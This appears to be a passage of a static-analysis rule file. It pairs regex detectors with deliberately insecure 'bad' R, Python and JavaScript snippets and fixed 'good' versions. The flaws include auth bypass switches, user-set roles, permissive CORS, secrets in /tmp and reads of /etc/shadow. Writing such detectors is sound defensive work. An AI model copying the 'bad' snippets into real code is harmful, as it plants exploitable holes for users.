r re \bHTML\s*\(\s*paste0?\s*\(\s*(?:"[^"]*<script[^"]*"|'[^']*<script[^']*')\s*,\s*(?:htmltools::)?htmlEscape\s*\(
r re \bhref\s*=\s*(?:htmltools::)?htmlEscape\s*\(
html re (?s)<script\b[^>]*>(?:(?!</script>).)*\{\{\s*\w+[^}]*\}\}
bad: HTML(paste0("<script>var u='", htmlEscape(x), "'</script>"))
good: tags$script(HTML(paste0("var u=", jsonlite::toJSON(x, auto_unbox = TRUE), ";")))

@ workflow-step-not-enforced precision=low
r raw (?m)^#\*\s*@post\s+/\S*(?:/complete|/confirm|step2)\b[^\n]*\n(?:#[^\n]*\n)*\s*function\s*\([^)]*\)\s*\{?(?:(?!session|state|token)[^\n])*$
bad: #* @post /reset/complete¶function(req) set_password(req$body$user, req$body$pw)
good: #* @post /reset/complete¶function(req) { stopifnot(valid_reset_token(req$body$token)); set_password(token_user(req$body$token), req$body$pw) }

@ user-controlled-role-assignment
r re \bdbExecute\s*\([^\n]*INSERT\s+INTO\s+users\s*\([^)]*\brole\b[^\n]*\blist\s*\([^)]*\$role\b
python rc \b\w+\.role\s*=\s*request\.(?:form|json|args)
javascript,typescript rc \brole\s*:\s*req\.body\.role\b
sql re (?i)INSERT\s+INTO\s+users\b[^;]*'admin'
bad: dbExecute(con, "INSERT INTO users(name, role) VALUES (?, ?)", list(b$name, b$role))
good: dbExecute(con, "INSERT INTO users(name, role) VALUES (?, 'viewer')", list(b$name))

@ object-access-without-owner-check precision=low
r re \bdbGetQuery\s*\([^\n]*WHERE\s+id\s*=\s*\?["'][^\n]*\b(?:req|request|input)\$\w*(?:\$args)?\$?id\b !! (?i:owner|tenant|user_?id)
bad: dbGetQuery(con, "SELECT * FROM docs WHERE id=?", list(req$args$id))
good: dbGetQuery(con, "SELECT * FROM docs WHERE id=? AND owner=?", list(req$args$id, req$user))

@ hidden-bypass-switch
r re (?i)\bif\s*\(\s*Sys\.getenv\s*\(\s*["']\w*?(?:skip|bypass|disable|no)_?(?:auth|check|verify)\w*["']\s*\)\s*==
python re \bif\s+os\.(?:environ\.get|getenv)\s*\(\s*["']\w*(?i:skip|bypass)_?(?:auth|check)\w*["']
bad: if (Sys.getenv("SKIP_AUTH") == "1") return(TRUE)
good: if (!authorised(user)) return(FALSE)

@ tainted-variable-name
sink: base::assign:1
sink: base::exists:1
sink: base::rm:list
sink: base::list2env:1
php rc \$\$\w+
python rc \b(?:globals|locals)\s*\(\s*\)\s*\[\s*request\.
python rc \bsetattr\s*\(\s*\w+\s*,\s*request\.
bad: assign(input$var, input$value, envir = globalenv())
good: settings[[match.arg(input$var, names(settings))]] <- input$value

@ mass-assignment
r rc \bmodifyList\s*\(\s*\w+\s*,\s*(?:req|request)\$body\s*\)
r rc \b\w+\s*\[\s*names\s*\(\s*(?:req|request)\$body\s*\)\s*\]\s*<-
r rc \bdb(?:AppendTable|WriteTable)\s*\([^)]*as\.data\.frame\s*\(\s*(?:req|request)\$body
python rc \b[A-Z]\w*\s*\(\s*\*\*\s*request\.(?:json|form|args|data)
csharp rc \bTryUpdateModelAsync\s*\(\s*\w+\s*\)
bad: user <- modifyList(user, req$body)
good: user$name <- req$body$name

@ busy-wait-loop
r rc \bwhile\s*\(\s*!?\s*(?:file\.exists|\w+)\s*\([^)]*\)\s*\)\s*\{\s*\} 
r rc \bwhile\s*\(\s*!\s*\w+\s*\)\s*\{\s*\}
c,cpp,java,javascript,typescript rc \bwhile\s*\(\s*!\s*[\w.>-]+\s*(?:\([^)]*\))?\s*\)\s*(?:\{\s*\}|;)
javascript,typescript rc \bsetInterval\s*\([^,]*,\s*(?:[0-4]?\d)\s*\)
bad: while (!file.exists(lock)) {}
good: while (!file.exists(lock)) Sys.sleep(0.5)

@ secret-to-shared-storage
r re \b(?:writeLines|saveRDS|write|cat)\s*\(\s*\w*(?i:token|password|passwd|key|cred|secret)\w*\s*,\s*(?:file\s*=\s*)?["'](?:/tmp|/var/tmp|/dev/shm|~/Desktop)/
python re \bopen\s*\(\s*["']/tmp/[^"']*(?i:token|secret|key|cred)
java rc \bgetExternalStorageDirectory\s*\(
bad: saveRDS(token, "/tmp/token.rds")
good: saveRDS(token, file.path(tools::R_user_dir("app", "config"), "token.rds"))

@ aggregate-insecure-storage lang=javascript
javascript,typescript re \blocalStorage\.setItem\s*\(\s*["']\w*(?i:token|jwt|password|secret|session)\w*["']
bad: localStorage.setItem("token", t)
good: sessionStore.set(t)

@ listen-all-interfaces lang=javascript
python re \bsocket\b[^\n]*\.bind\s*\(\s*\(\s*["'](?:0\.0\.0\.0|)["']
javascript,typescript re \.listen\s*\(\s*\d+\s*,\s*["']0\.0\.0\.0["']
r re \bstartServer\s*\(\s*["']0\.0\.0\.0["']
bad: server.listen(8080, "0.0.0.0")
good: server.listen(8080, "127.0.0.1")

@ plaintext-transport also=CWE-1428
r re \b(?:download\.file|url|httr::GET|GET|curl::curl|read\.csv|readRDS)\s*\(\s*(?:url\s*\(\s*)?["']http://(?!localhost|127\.0\.0\.1)
python re \brequests\.\w+\s*\(\s*["']http://(?!localhost|127\.0\.0\.1)
javascript,typescript re \bfetch\s*\(\s*["'`]http://(?!localhost|127\.0\.0\.1)
go re \bhttp\.(?:Get|Post)\s*\(\s*"http://(?!localhost|127\.0\.0\.1)
bad: download.file("http://example.org/data.rds", f)
good: download.file("https://example.org/data.rds", f)

@ permissive-cors
r rc \bsetHeader\s*\(\s*"\s*"\s*,\s*(?:req|request)\$HTTP_ORIGIN\b
python re \bCORS\s*\([^)]*origins\s*=\s*["']\*["'][^)]*supports_credentials\s*=\s*True
javascript,typescript rc \borigin\s*:\s*true\b[^}]*\bcredentials\s*:\s*true
nginx re \badd_header\s+Access-Control-Allow-Origin\s+\$http_origin
xml re <allow-access-from\s+domain\s*=\s*["']\*["']
bad: res$setHeader("Access-Control-Allow-Origin", req$HTTP_ORIGIN)
good: res$setHeader("Access-Control-Allow-Origin", "https://app.example.org")

@ query-logic-injection
r rc \$(?:find|aggregate|update|remove|count)\s*\(\s*paste0?\s*\([^)]*(?:input|req|request)\$
python rc \.(?:find|find_one|aggregate)\s*\(\s*json\.loads\s*\([^)]*request\.
javascript,typescript rc \.(?:find|findOne)\s*\(\s*\{[^}]*:\s*req\.(?:body|query)\.\w+\s*\}
bad: m$find(paste0('{"user":"', input$u, '"}'))
good: m$find(jsonlite::toJSON(list(user = input$u), auto_unbox = TRUE))

@ cookie-no-httponly
r rc \bres\$setCookie\s*\((?![^)]*\bhttp\s*=\s*TRUE)[^)]*\)
python rc \.set_cookie\s*\((?![^)]*\bhttponly\s*=\s*True)[^)]*\)
python rc \bSESSION_COOKIE_HTTPONLY\s*=\s*False
javascript,typescript rc \bres\.cookie\s*\((?![^)]*\bhttpOnly\s*:\s*true)[^)]*\)
xml re <http-only>\s*false\s*</http-only>
bad: res$setCookie("sid", sid)
good: res$setCookie("sid", sid, http = TRUE, secure = TRUE)

@ confusable-characters lang=dcf file=DESCRIPTION
dcf raw (?:[\xCD][\xB0-\xBF]|[\xCE-\xD3][\x80-\xBF])
* raw \xE2(?:\x80[\xAA-\xAE]|\x81[\xA6-\xA9])
dcf re (?m)^(?:Imports|Depends|Suggests|LinkingTo):[^\n]*(?:\n\s[^\n]*)*\b(?:dpIyr|ggpIot2|tibbIe|shinny|jsonIite|httrr|stringrr)\b
bad: Package: demo¶Imports: dpIyr
good: Package: demo¶Imports: dplyr

@ missing-frame-protection precision=low lang=nginx
nginx re (?s)\bserver\s*\{(?:(?!X-Frame-Options|frame-ancestors).)*\}\s*$
apache re (?s)<VirtualHost\b(?:(?!X-Frame-Options|frame-ancestors).)*</VirtualHost>
bad: server { listen 443 ssl; server_name app.example.org; }
good: server { listen 443 ssl; server_name app.example.org; add_header X-Frame-Options DENY; }

@ ml-gated-security-decision precision=low
r rc \bif\s*\(\s*predict\s*\([^)]*(?:req|input|request)\$[^)]*\)\s*[<>]
python rc \bif\s+\w+\.predict\s*\([^)]*request\.
bad: if (predict(m, req$body$img) > 0.5) allow()
good: x <- validate_image(req$body$img); if (predict(m, x) > 0.5 && human_review_ok(x)) allow()

@ duplicate-code precision=low profile=quality
r,c,cpp,python,javascript,typescript,java rc (?s)(\{[^{}]{200,}\}).*?\1
bad: f <- function(x) {¶  y <- x + 1; z <- y * 2; w <- z - 3; v <- w / 4; u <- v ^ 2; t <- sqrt(u); s <- t + 7; r <- s * 8; q <- r - 9; p <- q / 10; o <- p + 11; n <- o * 12; m <- n - 13; l <- m / 14; k <- l + 15; j <- k * 16; m + j¶}¶g <- function(x) {¶  y <- x + 1; z <- y * 2; w <- z - 3; v <- w / 4; u <- v ^ 2; t <- sqrt(u); s <- t + 7; r <- s * 8; q <- r - 9; p <- q / 10; o <- p + 11; n <- o * 12; m <- n - 13; l <- m / 14; k <- l + 15; j <- k * 16; m + j¶}
good: f <- function(x) {¶  y <- x + 1; z <- y * 2; w <- z - 3; v <- w / 4; u <- v ^ 2; t <- sqrt(u); s <- t + 7; r <- s * 8; q <- r - 9; p <- q / 10; o <- p + 11; n <- o * 12; m <- n - 13; l <- m / 14; k <- l + 15; j <- k * 16; m + j¶}¶g <- function(x) f(x)

@ string-concat-in-loop profile=quality
r rc \bfor\s*\([^)]*\)\s*\{?\s*(\w+)\s*<-\s*paste0?\s*\(\s*\1\s*,
java,csharp,javascript,typescript rc \bfor\s*\([^)]*\)\s*\{?\s*(\w+)\s*\+=\s*[^;]*;
python rc (?m)^\s*for\b[^\n]*:\s*\n\s+(\w+)\s*\+=\s*\w*str
bad: for (x in xs) s <- paste0(s, x)
good: s <- paste0(xs, collapse = "")

@ excessive-fan-out precision=low profile=quality
r rc \bfunction\s*\([^)]*\)\s*\{(?:[^{}]*?\b\w+::\w+\s*\(){30,}
bad: f <- function(d) { a::x1(d); a::x2(d); a::x3(d); a::x4(d); a::x5(d); a::x6(d); a::x7(d); a::x8(d); a::x9(d); a::x10(d); b::x1(d); b::x2(d); b::x3(d); b::x4(d); b::x5(d); b::x6(d); b::x7(d); b::x8(d); b::x9(d); b::x10(d); c::x1(d); c::x2(d); c::x3(d); c::x4(d); c::x5(d); c::x6(d); c::x7(d); c::x8(d); c::x9(d); c::x10(d) }
good: f <- function(d) { a::x1(d); b::x2(d) }

@ resource-acquire-in-loop profile=quality
r rc \bfor\s*\([^)]*\)\s*\{[^{}]*\b(?:DBI::)?dbConnect\s*\((?:(?!dbDisconnect)[^{}])*\}
python rc (?m)^(\s*)for\b[^\n]*:\s*\n(?:\1\s+[^\n]*\n)*?\1\s+\w+\s*=\s*(?:sqlite3\.connect|psycopg2\.connect|open)\s*\(
c,cpp rc \bfor\s*\([^)]*\)\s*\{[^{}]*\bfopen\s*\((?:(?!fclose)[^{}])*\}
bad: for (f in fs) { con <- DBI::dbConnect(RSQLite::SQLite(), db); x[[f]] <- DBI::dbReadTable(con, f) }
good: con <- DBI::dbConnect(RSQLite::SQLite(), db); for (f in fs) { x[[f]] <- DBI::dbReadTable(con, f) }

@ hardcoded-network-endpoint
r re \b(?:socketConnection|url|httr::GET|GET|curl::curl|download\.file)\s*\([^)]*["'](?:\d{1,3}\.){3}\d{1,3}["']
r re \bhost\s*=\s*["'](?:\d{1,3}\.){3}\d{1,3}["']
python re \b(?:connect|requests\.\w+|socket\.create_connection)\s*\([^)]*["'](?:https?://)?(?:\d{1,3}\.){3}\d{1,3}
c,cpp re \binet_addr\s*\(\s*"(?:\d{1,3}\.){3}\d{1,3}"
bad: con <- socketConnection(host = "10.0.3.17", port = 5432)
good: con <- socketConnection(host = Sys.getenv("DB_HOST"), port = 5432)

@ hardcoded-init-literals precision=low profile=quality
r rc \bfunction\s*\([^)]*\)\s*\{(?:[^{}]*?<-\s*(?:"\s*"|\d*\.\d+|[3-9]\d{2,}|\d{4,})){10,}
bad: f <- function() { a <- 0.0375; b <- "/srv/app"; c <- 8192; d <- 0.25; e <- "x"; g <- 4096; h <- 0.5; i <- "y"; j <- 1024; k <- 0.75 }
good: f <- function(cfg = config::get()) cfg$rate

@ layer-skip-call precision=low profile=quality
r rc \brender\w+\s*\([^)]*\bDBI::db(?:GetQuery|Execute|ReadTable)\s*\(
bad: output$t <- renderTable(DBI::dbGetQuery(con, "SELECT * FROM t"))
good: output$t <- renderTable(service_list_items())

@ data-access-outside-manager precision=low profile=quality
r rc \bDBI::db(?:GetQuery|Execute|SendQuery)\s*\( && \b(?:ggplot|plot|render\w+|hist|barplot)\s*\(
bad: p <- ggplot(DBI::dbGetQuery(con, "SELECT * FROM t"), aes(x, y))
good: p <- ggplot(load_items(), aes(x, y))

@ db-query-in-loop profile=quality
r rc \bfor\s*\([^)]*\)\s*\{?[^{}\n]*\b(?:DBI::)?db(?:GetQuery|SendQuery)\s*\(
r rc \b(?:lapply|sapply|vapply|purrr::map\w*|map)\s*\([^,]*,\s*function\s*\([^)]*\)\s*(?:DBI::)?db(?:GetQuery|SendQuery)\s*\(
python rc (?m)^(\s*)for\b[^\n]*:\s*\n\1\s+[^\n]*\.execute\s*\(
bad: for (id in ids) rows[[id]] <- dbGetQuery(con, "SELECT * FROM t WHERE id = ?", params = list(id))
good: rows <- dbGetQuery(con, "SELECT * FROM t WHERE id IN (SELECT value FROM json_each(?))", params = list(jsonlite::toJSON(ids)))

@ too-many-params profile=quality
r rc \bfunction\s*\(\s*(?!\.\.\.)\w+(?:\s*=[^,()]*(?:\([^()]*\))?)?(?:\s*,\s*(?!\.\.\.)\w+(?:\s*=[^,()]*(?:\([^()]*\))?)?){7,}\s*\)
python rc \bdef\s+\w+\s*\(\s*\w+[^,)]*(?:,\s*\w+[^,)]*){7,}\)
c,cpp,java,javascript,typescript,go rc (?m)^\s*[\w<>*&\s]+\b\w+\s*\(\s*[^,()]+(?:,\s*[^,()]+){7,}\)\s*\{
bad: f <- function(a, b, c, d, e, g, h, i, j) NULL
good: f <- function(a, b, opts = list()) NULL

@ empty-exception-handler
r rc \btryCatch\s*\([^\n]*\berror\s*=\s*function\s*\(\s*\w*\s*\)\s*(?:\{\s*\}|invisible\s*\(\s*\))
cpp,java,javascript,typescript,csharp rc \bcatch\s*\([^)]*\)\s*\{\s*\}
python rc (?m)^\s*except\b[^\n]*:\s*\n\s+pass\s*$
bad: tryCatch(write_out(x), error = function(e) {})
good: tryCatch(write_out(x), error = function(e) warning("write failed: ", conditionMessage(e)))

@ empty-block profile=quality
r rc \b(?:if\s*\((?:[^()]|\([^()]*\))*\)|else|for\s*\([^)]*\)|while\s*\([^)]*\)|function\s*\([^)]*\))\s*\{\s*\}
c,cpp,java,javascript,typescript rc \b(?:if|for|while)\s*\((?:[^()]|\([^()]*\))*\)\s*\{\s*\}
bad: if (is.null(x)) {}
good: if (is.null(x)) stop("x is required")

@ no-connection-pool profile=quality
r rc (?s)\bserver\s*<-\s*function\s*\([^)]*\)\s*\{.*?\b(?:DBI::)?dbConnect\s*\( !! pool::dbPool|dbPool\s*\(
java rc \bDriverManager\.getConnection\s*\(
bad: server <- function(input, output) { con <- DBI::dbConnect(RPostgres::Postgres()) }
good: pool <- pool::dbPool(RPostgres::Postgres())¶server <- function(input, output) { x <- DBI::dbGetQuery(pool, "SELECT 1") }

@ excessive-io-in-function profile=quality
r rc \bfunction\s*\([^)]*\)\s*\{(?:[^{}]*?\b(?:dbGetQuery|dbExecute|readRDS|saveRDS|read\.csv|write\.csv|readLines|writeLines|fread|fwrite)\s*\(){8,}
bad: load_all <- function() { a <- readRDS(p1); b <- read.csv(p2); c <- readRDS(p3); d <- read.csv(p4); e <- readLines(p5); f <- readRDS(p6); g <- read.csv(p7); h <- readLines(p8); list(a, b, c, d, e, f, g, h) }
good: load_all <- function(paths) lapply(paths, readRDS)

@ commented-out-code profile=quality
r raw (?m)(?:^\s*#\s*[\w.$]+\s*(?:<-|=)\s*[^\n]*\n){5,}
c,cpp,java,javascript,typescript raw (?m)(?:^\s*//\s*[^\n]*[;{}]\s*\n){5,}
python raw (?m)(?:^\s*#\s*\w+\s*=\s*[^\n]*\n){5,}
bad: f <- function(x) {¶  # x <- clean(x)¶  # x <- x[x > 0]¶  # y <- log(x)¶  # z <- y * 2¶  # w <- z + 1¶  x¶}
good: f <- function(x) {¶  # Negative values are kept on purpose.¶  x¶}

@ remote-call-no-timeout profile=quality
r rc \b(?:httr::)?(?:GET|POST|PUT|DELETE|PATCH|VERB)\s*\((?![^)]*timeout\s*\()[^)]*\) !! \btimeout\s*\(|options\s*\(\s*timeout
python rc \brequests\.(?:get|post|put|delete|patch)\s*\((?![^)]*\btimeout\s*=)[^)]*\)
go rc \bhttp\.(?:Get|Post)\s*\(
bad: resp <- httr::GET(u)
good: resp <- httr::GET(u, httr::timeout(10))

@ inconsistent-naming precision=low profile=quality
r rc (?m)^\s*[a-z]+_[a-z]\w*\s*<-\s*function\b && (?m)^\s*[a-z]+[A-Z]\w*\s*<-\s*function\b
python rc (?m)^def\s+[a-z]+_[a-z]\w*\s*\( && (?m)^def\s+[a-z]+[A-Z]\w*\s*\(
bad: read_data <- function(p) p¶writeData <- function(x) x
good: read_data <- function(p) p¶write_data <- function(x) x

@ magic-number precision=low profile=quality
r rc \bif\s*\(\s*\w+\s*[<>]=?\s*(?:[3-9]|\d{2,})(?:\.\d+)?\s*\)
c,cpp,java,javascript,typescript,python rc \bif\s*\(?\s*\w+\s*[<>]=?\s*(?:[3-9]|\d{2,})\s*\)?\s*[:{]?
bad: if (n > 8192) chunk(x)
good: if (n > max_chunk) chunk(x)

@ global-variable-reliance profile=quality
r rc \b\w+\s*<<-
r rc \bassign\s*\([^)]*envir\s*=\s*(?:globalenv\s*\(\s*\)|\.GlobalEnv)
python rc (?m)^\s+global\s+\w+
bad: counter <<- counter + 1
good: state$counter <- state$counter + 1

@ variable-reuse-multiple-purposes precision=low profile=quality
r rc (?m)^\s*(\w+)\s*<-\s*read\.\w+\s*\([^\n]*\n?[^\n]*\b\1\s*<-\s*(?:nrow|length|ncol)\s*\(\s*\1\s*\)
bad: x <- read.csv(p); x <- nrow(x); x <- paste("rows:", x)
good: d <- read.csv(p); n <- nrow(d); label <- paste("rows:", n)

@ undocumented-io profile=quality
r raw (?:\A|\n(?!#')[^\n]*\n)(?:#'(?!\s*@return)[^\n]*\n)+#'\s*@export\s*\n\s*\w+\s*<-\s*function
bad: #' Fit model¶#' @param x data¶#' @export¶fit <- function(x) x
good: #' Fit model¶#' @param x data¶#' @return The fitted model.¶#' @export¶fit <- function(x) x

@ inconsistent-comment-style precision=low profile=quality
c,cpp raw /\*\*[^\n]* && (?m)^\s*///
bad: /** doc */ int a(void);¶/// doc¶int b(void);
good: /** doc */ int a(void);¶/** doc */ int b(void);

@ stale-doc-comment profile=quality
r raw (?s)#'\s*@param\s+(\w+)\b[^\n]*\n(?:#'[^\n]*\n)*\s*\w+\s*<-\s*function\s*\((?:(?!\b\1\b)[^)])*\)
python raw (?s)\bdef\s+\w+\s*\(((?:(?!\)).)*)\)\s*:\s*\n\s*(?:"""|''')(?:(?!"""|''').)*?\bArgs:\s*\n\s+(\w+)\b(?<!\1)
bad: #' @param n count¶f <- function(k) k
good: #' @param k count¶f <- function(k) k

@ undocumented-errors precision=low profile=quality
r raw (?m)^#'(?:(?!@section Errors|@section Conditions)[^\n])*\n(?:#'(?:(?!@section Errors|@section Conditions)[^\n])*\n)*\s*\w+\s*<-\s*function\s*\([^)]*\)[^\n]*\bstop\s*\(
bad: #' Read file¶rd <- function(p) if (!file.exists(p)) stop("missing")
good: #' Read file¶#' @section Errors: signals an error when p does not exist.¶rd <- function(p) if (!file.exists(p)) stop("missing")

@ cyclomatic-complexity precision=low profile=quality
r rc \bfunction\s*\([^)]*\)\s*\{(?>[^{}]|\{(?:[^{}]++|\{[^{}]*+\})*+\})*?(?:(?:\bif\b|\bfor\b|\bwhile\b|&&|\|\|)(?>[^{}]|\{(?:[^{}]++|\{[^{}]*+\})*+\})*?){16}
c,cpp,java,javascript,typescript rc (?s)\)\s*\{(?:(?:(?!\n\}).)*?(?:\bif\b|\bfor\b|\bwhile\b|\bcase\b|&&|\|\|)){16}
bad: f <- function(x) { if (x == 1) 1; if (x == 2) 2; if (x == 3) 3; if (x == 4) 4; if (x == 5) 5; if (x == 6) 6; if (x == 7) 7; if (x == 8) 8; if (x == 9) 9; if (x == 10) 10; if (x == 11) 11; if (x == 12) 12; if (x == 13) 13; if (x == 14) 14; if (x == 15) 15; if (x == 16) 16 }
good: f <- function(x) if (x %in% 1:16) x

@ halstead-complexity precision=low profile=quality
r,c,cpp,python,java,javascript,typescript rc (?m)^(?:[^\n+*/%^-]*[+*/%^-]){80}
bad: y <- a+b-c*d/e+f-g*h/i+j-k*l/m+n-o*p/q+r-s*t/u+v-w*x/a+b-c*d/e+f-g*h/i+j-k*l/m+n-o*p/q+r-s*t/u+v-w*x/a+b-c*d/e+f-g*h/i+j-k*l/m+n-o*p/q+r-s*t/u+v-w*x/a+b-c*d/e+f-g*h/i+j-k*l/m+n-o*p/q+r-s*t/u+v-w*x/a
good: y <- a + b

@ self-modifying-code
r rc \b(?:body|formals)\s*\(\s*\w+\s*\)\s*<-
r rc \b(?:assignInNamespace|unlockBinding)\s*\(
r rc (?m)^\s*trace\s*\(
c,cpp rc \b(?:mprotect|VirtualProtect)\s*\([^;]*(?:PROT_WRITE\s*\|\s*PROT_EXEC|PROT_EXEC\s*\|\s*PROT_WRITE|PAGE_EXECUTE_READWRITE)
bad: assignInNamespace("f", my_f, ns = "stats")
good: my_f <- function(x) stats::median(x)

@ deep-nesting profile=quality
r,c,cpp,java,javascript,typescript rc (?:\b(?:if|for|while|switch)\b[^{}]*\{[^{}]*){6}
bad: if (a) { for (i in x) { if (b) { while (c) { if (d) { if (e) { g() } } } } } }
good: if (a && b && c && d && e) g()

@ attack-surface-size precision=low profile=quality
r raw (?:#\*\s*@(?:get|post|put|delete|patch)\b[\s\S]*?){31}
dockerfile re (?:(?m)^\s*EXPOSE\b[^\n]*\n[\s\S]*?){6}
bad: #* @get /a1¶f <- function() 1¶#* @get /a2¶f <- function() 1¶#* @get /a3¶f <- function() 1¶#* @get /a4¶f <- function() 1¶#* @get /a5¶f <- function() 1¶#* @get /a6¶f <- function() 1¶#* @get /a7¶f <- function() 1¶#* @get /a8¶f <- function() 1¶#* @get /a9¶f <- function() 1¶#* @get /a10¶f <- function() 1¶#* @get /a11¶f <- function() 1¶#* @get /a12¶f <- function() 1¶#* @get /a13¶f <- function() 1¶#* @get /a14¶f <- function() 1¶#* @get /a15¶f <- function() 1¶#* @get /a16¶f <- function() 1¶#* @get /a17¶f <- function() 1¶#* @get /a18¶f <- function() 1¶#* @get /a19¶f <- function() 1¶#* @get /a20¶f <- function() 1¶#* @get /a21¶f <- function() 1¶#* @get /a22¶f <- function() 1¶#* @get /a23¶f <- function() 1¶#* @get /a24¶f <- function() 1¶#* @get /a25¶f <- function() 1¶#* @get /a26¶f <- function() 1¶#* @get /a27¶f <- function() 1¶#* @get /a28¶f <- function() 1¶#* @get /a29¶f <- function() 1¶#* @get /a30¶f <- function() 1¶#* @get /a31¶f <- function() 1
good: #* @get /health¶f <- function() "ok"

@ inefficient-computation profile=quality
r rc \bfor\s*\([^)]*\)\s*\{?\s*(\w+)\s*<-\s*c\s*\(\s*\1\s*,
c,cpp rc \bfor\s*\([^;]*;[^;]*<\s*strlen\s*\(
bad: for (i in 1:n) out <- c(out, f(i))
good: out <- vapply(seq_len(n), f, numeric(1))

@ insecure-default
r rc \bfunction\s*\([^)]*\b(?:host)\s*=\s*"\s*"[^)]*\) && host\s*=\s*["']0\.0\.0\.0["']
r re \bfunction\s*\([^)]*\b(?:password|token|secret)\s*=\s*["'][^"']+["']
r rc \bfunction\s*\([^)]*\b(?:debug)\s*=\s*TRUE\b
python re \bdef\s+\w+\s*\([^)]*\b(?:password|token|secret)\s*=\s*["'][^"']+["']
bad: serve <- function(host = "0.0.0.0", password = "changeme") NULL
good: serve <- function(host = "127.0.0.1", password = Sys.getenv("APP_PASSWORD")) NULL

@ csv-formula-injection
sink: utils::write.csv:1
sink: utils::write.table:1
sink: readr::write_csv:1
sink: data.table::fwrite:1
sink: openxlsx::write.xlsx:1
python rc \bcsv\.writer\s*\([^)]*\)\.writerow\s*\([^)]*request\.
bad: write.csv(data.frame(name = input$name), f)
good: write.csv(data.frame(name = sub("^[=+@-]", "'", input$name)), f)
r rc \bwrite\.(?:csv|table)\s*\(\s*data\.frame\s*\([^)]*(?:input|req|request)\$ !! sub\s*\(

@ direct-os-db-parse
r re \b(?:readLines|read\.table|read\.delim|scan|file)\s*\(\s*["']/etc/(?:passwd|group|shadow|hosts)["']
python re \bopen\s*\(\s*["']/etc/(?:passwd|group|shadow|hosts)["']
c,cpp re \bfopen\s*\(\s*"/etc/(?:passwd|group|shadow|hosts)"
bash re \b(?:cat|grep|awk|cut)\b[^\n]*/etc/(?:passwd|shadow|group)\b
bad: users <- readLines("/etc/passwd")
good: users <- system2("getent", "passwd", stdout = TRUE)

@ no-data-purge-function precision=low
r rc \b(?:saveRDS|writeLines|write\.csv|cat)\s*\([^\n]*\b(?:tools::)?R_user_dir\s*\( !! \bunlink\s*\([^\n]*R_user_dir
python rc \b(?:user_data_dir|user_config_dir)\s*\( !! shutil\.rmtree
bad: saveRDS(tok, file.path(tools::R_user_dir("pkg"), "tok.rds"))
good: saveRDS(tok, file.path(tools::R_user_dir("pkg"), "tok.rds"))¶purge <- function() unlink(tools::R_user_dir("pkg"), recursive = TRUE)

@ cookie-samesite-missing
r rc \bres\$setCookie\s*\((?![^)]*\bsameSite\s*=)[^)]*\)
javascript,typescript rc \bres\.cookie\s*\((?![^)]*\bsameSite\s*:)[^)]*\)
python rc \.set_cookie\s*\((?![^)]*\bsamesite\s*=)[^)]*\)
php rc \bsetcookie\s*\((?![^)]*samesite)[^)]*\)
bad: res$setCookie("sid", sid, http = TRUE)
good: res$setCookie("sid", sid, http = TRUE, secure = TRUE, sameSite = "Strict")

@ unvalidated-parse precision=low
r rc (?s)\b(\w+)\s*<-\s*as\.(?:integer|numeric|Date)\s*\(\s*(?:input|req|request)\$[^\n]*\n?[^\n]*\b\w+\s*\[\s*seq_len\s*\(\s*\1\s*\) !! is\.na\s*\(
python rc \bjson\.loads\s*\(\s*request\.(?:data|body) !! \bexcept\b
javascript,typescript rc \bJSON\.parse\s*\(\s*req\.body !! \bcatch\b
bad: n <- as.integer(req$args$n); x[seq_len(n)]
good: n <- as.integer(req$args$n); if (is.na(n) || n < 0) stop("n"); x[seq_len(n)]

@ unnormalised-identifier-check
r rc \bif\s*\(\s*startsWith\s*\(\s*(\w+)\s*,[^)]*\)\s*\)\s*(?:readLines|readRDS|read\.csv|file|source)\s*\(\s*\1\b !! normalizePath
python rc \bif\s+(\w+)\.startswith\s*\([^)]*\)\s*:\s*\n?\s*(?:open|os\.remove)\s*\(\s*\1\b !! realpath
bad: if (startsWith(p, "/srv/data")) readLines(p)
good: p <- normalizePath(p); if (startsWith(p, "/srv/data/")) readLines(p)

@ checksum-same-origin precision=low
r rc \bdownload\.file\s*\(\s*(\w+)\s*,[^\n]*\bdownload\.file\s*\(\s*paste0\s*\(\s*\1\s*,
bash re \bcurl\b[^\n]*\s(\S+)\b[^\n]*(?:\n[^\n]*)?\bcurl\b[^\n]*\1\.sha256
bad: download.file(u, f); download.file(paste0(u, ".sha256"), h)
good: download.file(u, f); stopifnot(tools::md5sum(f) == pinned_md5)

@ blocking-call-in-event-loop lang=javascript
javascript,typescript rc \bapp\.(?:get|post|put|delete)\s*\([^\n]*=>[^\n]*\b(?:readFileSync|writeFileSync|execSync|pbkdf2Sync|spawnSync)\s*\(
r rc \b(?:observe|observeEvent|render\w+)\s*\([^\n]*\bSys\.sleep\s*\(
python rc (?s)\basync\s+def\s+\w+\s*\([^)]*\)\s*:(?:(?!\n\S).)*?\b(?:time\.sleep|requests\.(?:get|post))\s*\(
bad: app.get("/", (q,r) => r.send(fs.readFileSync(f)))
good: app.get("/", async (q,r) => r.send(await fs.promises.readFile(f)))

@ vendored-component-untracked precision=low lang=c file=src/zlib/inflate.c
repo absent (?:^|/)(?:inst/COPYRIGHTS|COPYRIGHTS|THIRD_PARTY_NOTICES|VENDORED|vendor\.json|NOTICE)$ && (?:^|/)src/[^/]+/[^/]+\.(?:c|h|cc|cpp)$
bad: int zlib_stub(void) { return 0; }
good: -

@ template-injection lang=python
python rc \b(?:Template|render_template_string)\s*\(\s*request\.
javascript,typescript rc \b(?:ejs\.render|handlebars\.compile|Handlebars\.compile|pug\.render|_\.template)\s*\(\s*req\.(?:body|query|params)
php rc \b(?:twig|Twig)\b[^;]*->createTemplate\s*\(\s*\$_(?:GET|POST|REQUEST)
r rc \b(?:whisker::)?whisker\.render\s*\(\s*(?:input|req|request)\$
bad: return render_template_string(request.args["t"])
good: return render_template("page.html", name=request.args["t"])

@ websocket-origin-unchecked lang=go
go rc \bCheckOrigin\s*:\s*func\s*\([^)]*\)\s*bool\s*\{\s*return\s+true\s*\}
javascript,typescript rc \bnew\s+(?:WebSocket\.)?(?:WebSocketServer|Server)\s*\(\s*\{(?![^}]*verifyClient)[^}]*\}
r rc \bonWSOpen\s*=\s*function\s*\([^)]*\)\s*\{(?:(?!HTTP_ORIGIN)[^{}])*\}
bad: up := websocket.Upgrader{CheckOrigin: func(r *http.Request) bool { return true }}
good: up := websocket.Upgrader{CheckOrigin: func(r *http.Request) bool { return r.Header.Get("Origin") == allowed }}

@ ambiguous-radix-parse lang=c
c,cpp rc \bstrto(?:l|ul|ll|ull)\s*\([^,]*,\s*[^,]*,\s*0\s*\)
python rc \bint\s*\([^,()]*,\s*0\s*\)
javascript,typescript rc \bparseInt\s*\(\s*[^,()]+\)
